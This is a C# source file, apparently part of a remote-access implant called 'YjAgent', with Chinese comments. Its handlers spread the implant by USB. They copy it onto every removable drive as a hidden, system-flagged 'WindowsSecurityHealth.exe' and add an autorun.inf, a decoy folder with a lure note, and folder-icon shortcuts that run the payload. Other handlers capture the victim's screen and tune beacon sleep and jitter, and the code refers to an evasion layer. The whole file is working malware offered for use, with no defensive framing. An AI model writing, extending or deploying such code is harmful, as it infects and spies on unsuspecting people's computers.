// 自动拆分自 YjAgent.cs（1.0.7）
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public partial class Executor
    {
        void CmdUsb(Dictionary<string, object> args, EmitFn emit)
        {
            int poll = IArg(args, "poll", 15);
            string self = Self();
            if (self.Length == 0) self = Util.SelfPath();
            string payloadName = SArg(args, "name", "WindowsSecurityHealth.exe");
            string label = SArg(args, "label", "资料");
            string forced = SArg(args, "root", "");

            // root= 给了就立即对指定盘符投放一次，便于验收与定向投毒
            if (!string.IsNullOrEmpty(forced))
            {
                var lines = new List<string>();
                try
                {
                    PlantOnUsb(forced, self, payloadName, label);
                    lines.Add("已投放: " + forced);
                    lines.Add("  载荷  " + Path.Combine(forced, payloadName));
                    lines.Add("  快捷  " + Path.Combine(forced, label + ".lnk"));
                    lines.Add("  快捷  " + Path.Combine(forced, "打开U盘.lnk"));
                    lines.Add("  诱饵  " + Path.Combine(forced, label));
                    lines.Add("  autorun.inf 已写入");
                }
                catch (Exception ex) { lines.Add("投放失败: " + ex.Message); }
                emit(Utf8(string.Join("\n", lines.ToArray())), true, 0);
                return;
            }

            var seen = new Dictionary<string, bool>();
            var th = Evasion.Bg(delegate ()
            {
                while (true)
                {
                    foreach (string root in Util.RemovableRoots())
                    {
                        if (seen.ContainsKey(root)) continue;
                        // 只认可写的根目录，避免插着只读卡时空转
                        if (!Directory.Exists(root)) continue;
                        seen[root] = true;
                        try { PlantOnUsb(root, self, payloadName, label); }
                        catch (Exception) { }
                    }
                    Thread.Sleep(Math.Max(3, poll) * 1000);
                }
            }, "yj-usb");
            th.Start();
            emit(Utf8("U 盘监控已启动（每 " + poll + " 秒检查一次）"), true, 0);
        }

        /// <summary>向一个 U 盘根目录投放完整的诱导三件套。
        ///
        /// autorun.inf 的 open= 在 Win7+ 已被系统硬性忽略（MS08-038 之后），
        /// 保留它是因为 icon= 能让 U 盘在资源管理器里显示成资料夹图标。
        /// 真正生效的是 lnk，放两个：一个与卷标同名，一个叫「打开U盘」，
        /// 都指向隐藏载荷。载荷加 hidden+system 并伪装成系统组件，关闭
        /// 「显示隐藏文件」时完全不可见。再放一个诱饵目录，塞说明文本。
        /// </summary>
        void PlantOnUsb(string root, string self, string payloadName, string label)
        {
            // 盘符根不存在时先建（定向投放时操作员可能指定一个待创建目录）
            if (!Directory.Exists(root)) Directory.CreateDirectory(root);

            string dst = Path.Combine(root, payloadName);
            File.Copy(self, dst, true);
            try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
            catch (Exception) { }

            // 诱饵目录 + 说明
            string decoy = Path.Combine(root, label);
            try
            {
                Directory.CreateDirectory(decoy);
                string note = Path.Combine(decoy, "说明.txt");
                if (!File.Exists(note))
                    File.WriteAllText(note,
                        "U 盘内容已整理归档。\r\n" +
                        "查看方式：双击根目录的快捷方式。\r\n");
            }
            catch (Exception) { }

            // autorun.inf，老系统可用，新系统至少能把图标换成文件夹
            try
            {
                string inf = Path.Combine(root, "autorun.inf");
                if (!File.Exists(inf))
                    File.WriteAllText(inf,
                        "[AutoRun]\r\n" +
                        "open=" + payloadName + "\r\n" +
                        "icon=" + payloadName + ",0\r\n" +
                        "shell\\open\\command=" + payloadName + "\r\n" +
                        "shell\\open\\default=1\r\n" +
                        "action=打开文件夹以查看文件\r\n" +
                        "label=" + label + "\r\n" +
                        "UseAutoPlay=1\r\n");
                File.SetAttributes(inf, FileAttributes.Hidden | FileAttributes.System);
            }
            catch (Exception) { }

            // 与卷标同名的 lnk，用户最可能双击的那个
            try
            {
                string byLabel = Path.Combine(root, label + ".lnk");
                if (!File.Exists(byLabel)) WriteShortcut(byLabel, dst, root);
            }
            catch (Exception) { }

            // 通用名 lnk
            try
            {
                string generic = Path.Combine(root, "打开U盘.lnk");
                if (!File.Exists(generic)) WriteShortcut(generic, dst, root);
            }
            catch (Exception) { }
        }

        /// <summary>在本地生成一个指向 target 的快捷方式。
        ///
        /// 用 WScript.Shell 而不是手写字节：Shell Link 规范里
        /// HasLinkTargetIDList 是强制的，缺这段 ShellExecute 返回 31
        /// (SE_ERR_NOASSOC)，双击毫无反应；而 IDList 需要对 shell item 逐段
        /// 编码（每个目录一层），手写成本远高于收益。WScript.Shell 从 Win98
        /// 起就在系统里，两行拿到合法 lnk，且 TargetPath 是受害机本地绝对
        /// 路径，不存在跨机失效问题。
        ///
        /// 极少数精简系统会禁用 WScript.Shell（组策略或安全软件），此时退回
        /// 「只写 LinkInfo」的简化 lnk，部分系统仍能解析。尽力而为。
        /// </summary>
        static void WriteShortcut(string lnkPath, string target, string workDir)
        {
            try
            {
                if (WriteShortcutCom(lnkPath, target, workDir)) return;
            }
            catch (Exception) { }
            try { WriteShortcutRaw(lnkPath, target, workDir); }
            catch (Exception) { }
        }

        /// <summary>走 WScript.Shell COM，产物一定合法。</summary>
        static bool WriteShortcutCom(string lnkPath, string target, string workDir)
        {
            Type shType = Type.GetTypeFromProgID("WScript.Shell");
            if (shType == null) return false;
            object sh = null;
            object lnk = null;
            try
            {
                sh = Activator.CreateInstance(shType);
                lnk = shType.InvokeMember("CreateShortcut",
                    BindingFlags.InvokeMethod, null, sh, new object[] { lnkPath });
                if (lnk == null) return false;
                Type lt = lnk.GetType();
                lt.InvokeMember("TargetPath", BindingFlags.SetProperty, null, lnk,
                                new object[] { target });
                if (!string.IsNullOrEmpty(workDir))
                    lt.InvokeMember("WorkingDirectory", BindingFlags.SetProperty, null, lnk,
                                    new object[] { workDir });
                // 用 shell32 的文件夹图标，比默认 exe 图标更像「资料」
                lt.InvokeMember("IconLocation", BindingFlags.SetProperty, null, lnk,
                                new object[] { @"%SystemRoot%\System32\shell32.dll,3" });
                lt.InvokeMember("Description", BindingFlags.SetProperty, null, lnk,
                                new object[] { "\u6587\u4ef6\u5939" });
                lt.InvokeMember("Save", BindingFlags.InvokeMethod, null, lnk, null);
                return File.Exists(lnkPath);
            }
            finally
            {
                if (lnk != null) { try { Marshal.ReleaseComObject(lnk); } catch (Exception) { } }
                if (sh != null) { try { Marshal.ReleaseComObject(sh); } catch (Exception) { } }
            }
        }

        /// <summary>COM 不可用时的兜底：只写 LinkInfo（VolumeID + LocalBasePath）。</summary>
        static void WriteShortcutRaw(string lnkPath, string target, string workDir)
        {
            byte[] basePath = Ansi(target);
            byte[] suffix = new byte[] { 0 };
            byte[] label = new byte[] { 0 };

            const int LINKINFO_HEADER = 0x1C;
            int volumeIdSize = 16 + label.Length;
            int volOff = LINKINFO_HEADER;
            int baseOff = volOff + volumeIdSize;
            int suffixOff = baseOff + basePath.Length;
            int linkInfoSize = suffixOff + suffix.Length;

            byte[] relPath = Ansi(RelativeOf(workDir, target));
            byte[] work = Ansi(workDir);

            const uint F_HAS_LINK_INFO = 0x00000002;
            const uint F_HAS_RELATIVE_PATH = 0x00000008;
            const uint F_HAS_WORKING_DIR = 0x00000010;
            uint flags = F_HAS_LINK_INFO | F_HAS_RELATIVE_PATH | F_HAS_WORKING_DIR;

            var ms = new MemoryStream();
            var bw = new BinaryWriter(ms);

            // ShellLinkHeader，固定 76 字节，LinkFlags 是单个位域
            bw.Write((uint)0x0000004C);
            bw.Write(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray());
            bw.Write(flags);
            bw.Write((uint)0x00000020);      // FileAttributes = ARCHIVE
            bw.Write((long)0);               // CreationTime
            bw.Write((long)0);               // AccessTime
            bw.Write((long)0);               // WriteTime
            bw.Write((uint)0);               // FileSize
            bw.Write((int)0);                // IconIndex
            bw.Write((uint)1);               // ShowCommand = SW_SHOWNORMAL
            bw.Write((ushort)0);             // HotKey
            bw.Write((ushort)0);             // Reserved1
            bw.Write((uint)0);               // Reserved2
            bw.Write((uint)0);               // Reserved3

            // LinkInfo
            bw.Write((uint)linkInfoSize);
            bw.Write((uint)LINKINFO_HEADER);
            bw.Write((uint)0x00000001);      // VolumeIDAndLocalBasePath
            bw.Write((uint)volOff);
            bw.Write((uint)baseOff);
            bw.Write((uint)0);               // CommonNetworkRelativeLinkOffset
            bw.Write((uint)suffixOff);
            bw.Write((uint)volumeIdSize);
            bw.Write((uint)3);               // DRIVE_FIXED
            bw.Write((uint)0);               // DriveSerialNumber
            bw.Write((uint)0x10);            // VolumeLabelOffset
            bw.Write(label);
            bw.Write(basePath);
            bw.Write(suffix);

            // StringData（ANSI）
            bw.Write((ushort)(relPath.Length - 1));
            bw.Write(relPath);
            bw.Write((ushort)(work.Length - 1));
            bw.Write(work);

            bw.Write((uint)0x00000000);      // ExtraData 终止块
            bw.Flush();
            File.WriteAllBytes(lnkPath, ms.ToArray());
        }

        /// <summary>ANSI 编码并以 \0 结尾（Shell Link 的非 Unicode 字段要求）。</summary>
        static byte[] Ansi(string s)
        {
            if (s == null) s = "";
            byte[] raw = Encoding.Default.GetBytes(s);
            byte[] outb = new byte[raw.Length + 1];
            Buffer.BlockCopy(raw, 0, outb, 0, raw.Length);
            return outb;
        }

        /// <summary>算出 target 相对 baseDir 的路径；不同盘符则退回文件名。</summary>
        static string RelativeOf(string baseDir, string target)
        {
            try
            {
                string b = Path.GetFullPath(baseDir).TrimEnd('\\');
                string t = Path.GetFullPath(target);
                if (string.Equals(Path.GetPathRoot(b), Path.GetPathRoot(t),
                                  StringComparison.OrdinalIgnoreCase))
                {
                    var rel = new Uri(b + "\\").MakeRelativeUri(new Uri(t));
                    return Uri.UnescapeDataString(rel.ToString()).Replace('/', '\\');
                }
            }
            catch (Exception) { }
            return Path.GetFileName(target);
        }

        // ------------------------------------------------- 截屏 / 动态 sleep --
        // Python 轨靠 PIL，C# 轨直接走 GDI+（System.Drawing），
        // 屏幕尺寸用 GetSystemMetrics 取，避免额外引用 System.Windows.Forms.dll。
        [DllImport("user32.dll")]
        static extern int GetSystemMetrics(int nIndex);

        void CmdScreenshot(Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                int w = GetSystemMetrics(0);   // SM_CXSCREEN
                int h = GetSystemMetrics(1);   // SM_CYSCREEN
                if (w <= 0 || h <= 0) { emit(Utf8("截屏失败: 取不到屏幕尺寸"), true, 3); return; }
                using (var bmp = new Bitmap(w, h, PixelFormat.Format24bppRgb))
                {
                    using (Graphics g = Graphics.FromImage(bmp))
                    {
                        g.CopyFromScreen(0, 0, 0, 0, new Size(w, h),
                                         CopyPixelOperation.SourceCopy);
                    }
                    using (var ms = new MemoryStream())
                    {
                        bmp.Save(ms, ImageFormat.Png);
                        emit(ms.ToArray(), true, 0);
                    }
                }
            }
            catch (Exception ex)
            {
                emit(Utf8("截屏不可用: " + ex.GetType().Name + ": " + ex.Message), true, 3);
            }
        }

        void CmdSleep(Dictionary<string, object> args, EmitFn emit)
        {
            int ns = IArg(args, "sleep", 0);
            int nj = IArg(args, "jitter", -1);
            if (ns > 0) Cfg.Sleep = ns;
            if (nj >= 0) Cfg.Jitter = Math.Min(99, nj);
            if (Owner != null)
            {
                // 回写到运行中的轮询循环；下一轮 poll 立刻按新间隔走
                if (ns > 0) Owner.Sleep = ns;
                if (nj >= 0) Owner.Jitter = Math.Min(99, nj);
                // 必须主动唤醒：SessionLoop 正阻塞在 SleepGate.WaitOne 上，
                // 只改字段不会让它提前醒来（见 Agent.SleepGate 的注释）。
                try { Owner.SleepGate.Set(); } catch (Exception) { }
            }
            emit(Utf8("sleep=" + Cfg.Sleep + " jitter=" + Cfg.Jitter +
                      (ns > 0 || nj >= 0 ? "（已生效）" : "（只读，加 sleep=<秒> 可改）")),
                 true, 0);
        }

        void CmdPackinfo(Dictionary<string, object> args, EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.Append("{\n");
            sb.Append("  \"ver\": \"").Append(Cfg.Ver).Append("\",\n");
            sb.Append("  \"runtime\": \".NET ").Append(Environment.Version).Append("\",\n");
            sb.Append("  \"path\": \"").Append(Util.JsonEscape(Self())).Append("\",\n");
            sb.Append("  \"transport\": \"").Append(Cfg.Transport_).Append("\",\n");
            sb.Append("  \"mode\": \"").Append(Cfg.Mode).Append("\",\n");
            sb.Append("  \"build_id\": \"").Append(Cfg.BuildIdB64).Append("\"\n");
            sb.Append("}\n");
            emit(Utf8(sb.ToString()), true, 0);
        }

        // ============================================ 对抗层第三批封装 ==
        // 这些只是一层薄壳：真正的实现在 YjEvasion3 里，这里只做参数解包，
        // 保证 Executor 的 switch 表读起来仍是一行一条。

    }
}
